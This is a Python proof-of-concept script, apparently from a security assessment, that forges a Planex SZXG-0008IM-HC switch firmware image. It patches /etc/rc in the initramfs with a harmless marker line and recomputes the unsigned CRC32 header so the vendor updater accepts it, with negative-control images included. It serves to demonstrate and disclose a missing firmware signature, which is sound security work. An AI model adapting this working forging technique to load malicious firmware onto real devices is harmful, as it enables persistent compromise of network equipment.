#!/usr/bin/env python3
"""B15-06: forge a Planex SZXG-0008IM-HC firmware image that the vendor updater accepts.

Starting from the vendor image, the initramfs script /etc/rc (inside the gzip CPIO that is
embedded in the LZMA kernel image) gets one extra line, the kernel is re-compressed and the
64-byte bix header is fixed up with plain zlib.crc32 - there is no key or signature anywhere.

  evil.bix         payload modified, magic + both CRC32 fields recomputed  -> accepted
  evil_badcrc.bix  same payload, header CRCs left at the vendor values     -> rejected (0x2f)
  evil_badmagic.bix vendor payload, magic 0x83800001, CRCs consistent      -> rejected (0x30)

usage: forge_fw.py <vendor.bix> <outdir>
"""
import lzma, os, struct, sys, zlib

MARKER = b'\necho "B15-06 FORGED FIRMWARE" > /etc/forged_marker\n'
MARKER_OFF = len("#!/bin/sh\n\n")            # second line of the script


def patch_cpio(cpio):
    """Insert MARKER into /etc/rc inside a newc CPIO archive, keeping every other entry."""
    out, off, done = bytearray(), 0, False
    while off + 110 <= len(cpio):
        assert cpio[off:off + 6] == b"070701"
        hdr = bytearray(cpio[off:off + 110])
        f = lambda i: int(hdr[6 + 8 * i:14 + 8 * i], 16)
        size, namesize = f(6), f(11)
        name = bytes(cpio[off + 110:off + 110 + namesize])
        off = (off + 110 + namesize + 3) & ~3
        data = bytes(cpio[off:off + size])
        off = (off + size + 3) & ~3
        if name.startswith(b"TRAILER!!!"):
            break
        if name == b"etc/rc\0":
            assert data.startswith(b"#!/bin/sh\n\n") and not done
            data, done = data[:MARKER_OFF] + MARKER + data[MARKER_OFF:], True
            hdr[54:62] = ("%08X" % len(data)).encode()
        out += hdr + name + b"\0" * (-(110 + namesize) % 4) + data + b"\0" * (-size % 4 if name != b"etc/rc\0" else -len(data) % 4)
    assert done
    out += cpio[off - ((110 + 9 + 3) & ~3):]       # the original TRAILER record and its padding
    return bytes(out)


def fix_header(hdr, payload):
    """Recompute what the vendor sal_sys_fwImageCrc32_check() compares (magic + two CRC32s)."""
    hdr = bytearray(hdr)
    struct.pack_into(">I", hdr, 0x0C, len(payload))                  # image size
    struct.pack_into(">I", hdr, 0x18, zlib.crc32(payload) & 0xFFFFFFFF)   # data CRC32
    hcrc = zlib.crc32(hdr[:4] + b"\0\0\0\0" + hdr[8:]) & 0xFFFFFFFF  # header CRC32 (own field zeroed)
    struct.pack_into(">I", hdr, 0x04, hcrc)
    return bytes(hdr)


def vendor_check(bix):
    """Python model of libsal!sal_sys_fwImageCrc32_check (0 = OK, 0x30 magic, 0x2f CRC)."""
    hdr = bytearray(bix[:64])
    if struct.unpack_from(">I", hdr, 0)[0] != 0x83800000:
        return 0x30
    stored, size, dcrc = struct.unpack_from(">I", hdr, 4)[0], struct.unpack_from(">I", hdr, 12)[0], struct.unpack_from(">I", hdr, 24)[0]
    struct.pack_into(">I", hdr, 4, 0)
    if zlib.crc32(hdr) & 0xFFFFFFFF != stored:
        return 0x2f
    return 0 if zlib.crc32(bix[64:64 + size]) & 0xFFFFFFFF == dcrc else 0x2f


def main():
    src, out = sys.argv[1], sys.argv[2]
    os.makedirs(out, exist_ok=True)
    bix = open(src, "rb").read()
    hdr, kernel = bix[:64], lzma.LZMADecompressor(format=lzma.FORMAT_ALONE).decompress(bix[64:])
    z = zlib.decompressobj(31)
    cpio = z.decompress(kernel[0x4872D8:])
    trailing = z.unused_data
    print("[*] vendor gzip stream ends at kernel.bin+%#x, trailing bytes after it: %d" % (0x4872D8 + len(kernel[0x4872D8:]) - len(trailing), len(trailing)))
    new_cpio = patch_cpio(cpio)
    gz = zlib.compressobj(9, zlib.DEFLATED, 31)
    new_kernel = kernel[:0x4872D8] + gz.compress(new_cpio) + gz.flush() + trailing
    filt = [{"id": lzma.FILTER_LZMA1, "preset": 9, "dict_size": 1 << 26, "lc": 3, "lp": 0, "pb": 2}]
    payload = bytearray(lzma.compress(new_kernel, format=lzma.FORMAT_ALONE, filters=filt))
    assert payload[0] == 0x5D and struct.unpack("<I", payload[1:5])[0] == 1 << 26, bytes(payload[:5])   # lc/lp/pb + 64 MiB dict
    struct.pack_into("<Q", payload, 5, 0xFFFFFFFFFFFFFFFF)          # vendor stream also stores "unknown size"
    evil = fix_header(hdr, payload) + bytes(payload)
    badcrc = bytearray(evil)
    badcrc[4:8], badcrc[24:28] = hdr[4:8], hdr[24:28]               # CRC fields of the untouched vendor image
    badmagic = bytearray(fix_header(hdr, bix[64:]))
    struct.pack_into(">I", badmagic, 0, 0x83800001)
    badmagic = fix_header(badmagic, bix[64:]) + bix[64:]
    for name, blob in (("evil.bix", evil), ("evil_badcrc.bix", bytes(badcrc)), ("evil_badmagic.bix", bytes(badmagic))):
        open(os.path.join(out, name), "wb").write(blob)
        print("[+] %-18s %9d bytes  magic=%#010x  vendor check model -> %#x  sha256=%s" % (
            name, len(blob), struct.unpack_from(">I", blob, 0)[0], vendor_check(blob), __import__("hashlib").sha256(blob).hexdigest()))
    print("[=] vendor image     %9d bytes  vendor check model -> %#x" % (len(bix), vendor_check(bix)))
    k2 = lzma.LZMADecompressor(format=lzma.FORMAT_ALONE).decompress(evil[64:])
    c2 = zlib.decompressobj(31).decompress(k2[0x4872D8:])
    print("[*] round trip: kernel prefix (0..0x4872d8) identical to vendor: %s; initramfs CPIO from the forged image "
          "equals the patched CPIO: %s; marker line present in forged /etc/rc: %s" % (
              k2[:0x4872D8] == kernel[:0x4872D8], c2 == new_cpio, MARKER.strip() in new_cpio))

if __name__ == "__main__":
    main()
